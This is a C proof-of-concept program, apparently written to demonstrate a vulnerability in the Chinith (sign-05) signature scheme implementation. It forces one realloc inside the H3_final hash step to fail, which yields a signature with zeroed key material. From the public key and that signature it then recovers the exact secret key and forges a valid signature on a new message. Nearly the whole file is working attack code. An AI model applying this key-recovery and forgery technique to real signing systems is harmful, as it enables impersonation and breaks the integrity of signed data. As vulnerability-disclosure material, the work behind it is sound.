/*
 * Standalone witness driver for Chinith (sign-05) H3_final realloc failure:
 * failing the single candidate-owned realloc(NULL, rootkey_len + iv_pre_len)
 * inside new_hash_final (called by H3_final -> hash_r_iv) leaves ctx->output
 * NULL and ctx->output_bytes_len 0, so new_hash_squeeze zeroes both rootkey
 * and iv_pre. sig_sign returns 0 with a signature accepted by sig_verify;
 * from (pk, sig) alone, recomputing vole_commit(0, H4(iv_pre)) recovers the
 * exact secret key sk and forges a valid signature on a fresh message.
 */
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "bavc.h"
#include "drng.h"
#include "params.h"
#include "random_oracle.h"
#include "sig_impl_internal.h"
#include "utils.h"
#include "vole.h"

extern unsigned long long sig_get_pk_len_bytes(void);
extern unsigned long long sig_get_sk_len_bytes(void);
extern unsigned long long sig_get_sn_len_bytes(void);
extern int sig_keygen(unsigned char *pk, unsigned long long *pk_len_bytes,
                      unsigned char *sk, unsigned long long *sk_len_bytes);
extern int sig_sign(unsigned char *sk, unsigned long long sk_len_bytes,
                    unsigned char *m, unsigned long long m_len_bytes,
                    unsigned char *sn, unsigned long long *sn_len_bytes);
extern int sig_verify(unsigned char *pk, unsigned long long pk_len_bytes,
                      unsigned char *sn, unsigned long long sn_len_bytes,
                      unsigned char *m, unsigned long long m_len_bytes);

extern const params_t *PARAMS_FN(void);

DRNG_ctx drng_algorithm;

void *__real_realloc(void *ptr, size_t sz);

static int armed = 0;
static size_t target_sz = 0;
static int target_occ = 0;
static int seen_occ = 0;
static int hits = 0;

void *__wrap_realloc(void *ptr, size_t sz) {
    if (armed && ptr == NULL && sz == target_sz) {
        seen_occ++;
        if (seen_occ == target_occ) {
            hits++;
            return NULL;
        }
    }
    return __real_realloc(ptr, sz);
}

#if TIGHT_H4
#define ROOTKEY_LEN(p) ((p)->lambda_prg_bytes)
#define IV_PRE_LEN(p)  ((p)->lambda_iv_bytes)
#elif defined(IV_PRE_SIZE)
#define ROOTKEY_LEN(p) ((p)->lambda_bytes)
#define IV_PRE_LEN(p)  ((unsigned int)IV_PRE_SIZE)
#else
#define ROOTKEY_LEN(p) ((p)->lambda_bytes)
#define IV_PRE_LEN(p)  ((unsigned int)SALT_SIZE)
#endif

static int recover_sk_from_public(const params_t *params,
                                  const uint8_t *pk, const uint8_t *sig,
                                  uint8_t *sk_out) {
    const unsigned int lam_b = params->lambda_bytes;
    const unsigned int rk_b = ROOTKEY_LEN(params);
#if HAS_LAMBDA_F
    const unsigned int lam_f = params->lambda_f;
#else
    const unsigned int lam_f = params->lambda;
#endif
    uint8_t *rk_zero = calloc(1, rk_b);
    uint8_t iv[IV_SIZE];
    if (!rk_zero) return -1;

#if TIGHT_H4
    hash_iv(params, iv, dsignature_iv_pre(params, sig), params->lambda);
#else
    hash_iv(iv, dsignature_iv_pre(params, sig), params->lambda);
#endif

    bavc_t bavc;
    uint8_t *c = malloc((size_t)(params->tau - 1) * params->ell_hat_bytes);
    uint8_t *u = malloc(params->ell_hat_bytes);
    uint8_t **V = malloc(lam_f * sizeof(uint8_t *));
    if (!c || !u || !V) {
        free(rk_zero); free(c); free(u); free(V);
        return -1;
    }
    V[0] = calloc(lam_f, params->ell_hat_bytes);
    if (!V[0]) {
        free(rk_zero); free(c); free(u); free(V);
        return -1;
    }
    for (unsigned int i = 1; i < lam_f; i++) {
        V[i] = V[0] + (size_t)i * params->ell_hat_bytes;
    }

    vole_commit(params, rk_zero, iv, params->ell_hat_bits, &bavc, c, u, V);

    uint8_t w0[64];
    xor_u8_array(u, dsignature_d(params, sig), w0, lam_b);

    memcpy(sk_out, pk, lam_b);
#if IS_SM4_NON_EM
    static const uint32_t fk[4] = {
        0xa3b1bac6u, 0x56aa3350u, 0x677d9197u, 0xb27022dcu
    };
    for (int i = 0; i < 4; i++) {
        uint32_t k_be = ((uint32_t)w0[4 * i + 0] << 24)
                      | ((uint32_t)w0[4 * i + 1] << 16)
                      | ((uint32_t)w0[4 * i + 2] << 8)
                      | ((uint32_t)w0[4 * i + 3]);
        uint32_t mk_be = k_be ^ fk[i];
        sk_out[lam_b + 4 * i + 0] = (uint8_t)(mk_be >> 24);
        sk_out[lam_b + 4 * i + 1] = (uint8_t)(mk_be >> 16);
        sk_out[lam_b + 4 * i + 2] = (uint8_t)(mk_be >> 8);
        sk_out[lam_b + 4 * i + 3] = (uint8_t)(mk_be);
    }
#else
    memcpy(sk_out + lam_b, w0, lam_b);
#endif

    free(rk_zero);
    free(c);
    free(u);
    free(V[0]);
    free(V);
    bavc_clear(&bavc);
    return 0;
}

static int is_all_zero(const uint8_t *p, size_t n) {
    for (size_t i = 0; i < n; i++) {
        if (p[i] != 0) return 0;
    }
    return 1;
}

int main(int argc, char **argv) {
    unsigned char seed[48];
    for (int i = 0; i < 48; i++) seed[i] = (unsigned char)(0x31 + i);
    if (init_random_number(&drng_algorithm, seed, sizeof(seed)) != 0) return 2;

    unsigned long long pklen = sig_get_pk_len_bytes();
    unsigned long long sklen = sig_get_sk_len_bytes();
    unsigned long long snlen = sig_get_sn_len_bytes();
    uint8_t *pk = calloc(1, (size_t)pklen);
    uint8_t *sk = calloc(1, (size_t)sklen);
    uint8_t *sk_rec = calloc(1, (size_t)sklen);
    uint8_t *sn_ctrl = calloc(1, (size_t)snlen);
    uint8_t *sn_oom = calloc(1, (size_t)snlen);
    uint8_t *sn_forge = calloc(1, (size_t)snlen);
    if (!pk || !sk || !sk_rec || !sn_ctrl || !sn_oom || !sn_forge) return 2;

    unsigned long long pkl = pklen, skl = sklen;
    unsigned long long snl_c = snlen, snl_o = snlen, snl_f = snlen;
    unsigned char msg1[] = "victim_msg1";
    unsigned char msg2[] = "forged_fresh_msg";
    unsigned char msg2_flip[] = "forged_fresh_msf";

    if (sig_keygen(pk, &pkl, sk, &skl) != 0) return 2;
    const params_t *params = PARAMS_FN();
    const size_t h3_out = (size_t)ROOTKEY_LEN(params) + (size_t)IV_PRE_LEN(params);
    int occ = (argc > 1) ? atoi(argv[1]) : 1;

    /* 1. Control: unfaulted signature */
    int rc_sc = sig_sign(sk, skl, msg1, sizeof(msg1) - 1, sn_ctrl, &snl_c);
    int rc_vc = sig_verify(pk, pkl, sn_ctrl, snl_c, msg1, sizeof(msg1) - 1);
    int iv_ctrl_zero = is_all_zero(dsignature_iv_pre(params, sn_ctrl), IV_PRE_LEN(params));
    if (recover_sk_from_public(params, pk, sn_ctrl, sk_rec) != 0) return 2;
    int ctrl_sk_eq = (memcmp(sk_rec, sk, (size_t)sklen) == 0);
    int rc_vf_ctrl = -1;
#if IS_EM
    /* EM unpack_private_key rejects (SK_KEY[0]&3)==3 before initializing witness (#321) */
    if ((sk_rec[params->lambda_bytes] & 3u) != 3u)
#endif
    {
        snl_f = snlen;
        int rc_sf_ctrl = sig_sign(sk_rec, skl, msg2, sizeof(msg2) - 1, sn_forge, &snl_f);
        rc_vf_ctrl = (rc_sf_ctrl == 0)
            ? sig_verify(pk, pkl, sn_forge, snl_f, msg2, sizeof(msg2) - 1)
            : -1;
    }

    /* 2. Positive: fail only the H3_final realloc(NULL, h3_out) */
    target_sz = h3_out;
    target_occ = occ;
    seen_occ = 0;
    hits = 0;
    armed = 1;
    int rc_so = sig_sign(sk, skl, msg1, sizeof(msg1) - 1, sn_oom, &snl_o);
    armed = 0;
    int rc_vo = sig_verify(pk, pkl, sn_oom, snl_o, msg1, sizeof(msg1) - 1);
    int iv_oom_zero = is_all_zero(dsignature_iv_pre(params, sn_oom), IV_PRE_LEN(params));

    if (recover_sk_from_public(params, pk, sn_oom, sk_rec) != 0) return 2;
    int oom_sk_eq = (memcmp(sk_rec, sk, (size_t)sklen) == 0);
    snl_f = snlen;
    int rc_sf = sig_sign(sk_rec, skl, msg2, sizeof(msg2) - 1, sn_forge, &snl_f);
    int rc_vf = (rc_sf == 0)
        ? sig_verify(pk, pkl, sn_forge, snl_f, msg2, sizeof(msg2) - 1)
        : -99;
    int rc_vf_flip = (rc_sf == 0)
        ? sig_verify(pk, pkl, sn_forge, snl_f, msg2_flip, sizeof(msg2_flip) - 1)
        : -99;

    printf("%s: H3_final_realloc=%zuB hits=%d | ctrl(sign=%d vfy=%d iv0=%d sk_eq=%d forge_vfy=%d) | oom(sign=%d vfy=%d iv0=%d sk_eq=%d forge_vfy=%d flip_vfy=%d)\n",
           SET_LABEL, h3_out, hits,
           rc_sc, rc_vc, iv_ctrl_zero, ctrl_sk_eq, rc_vf_ctrl,
           rc_so, rc_vo, iv_oom_zero, oom_sk_eq, rc_vf, rc_vf_flip);

    int ok = (rc_sc == 0 && rc_vc == 0 && !iv_ctrl_zero && !ctrl_sk_eq && rc_vf_ctrl != 0 &&
              hits == 1 && rc_so == 0 && rc_vo == 0 && iv_oom_zero && oom_sk_eq &&
              rc_vf == 0 && rc_vf_flip != 0);

    free(pk); free(sk); free(sk_rec);
    free(sn_ctrl); free(sn_oom); free(sn_forge);
    return ok ? 0 : 1;
}
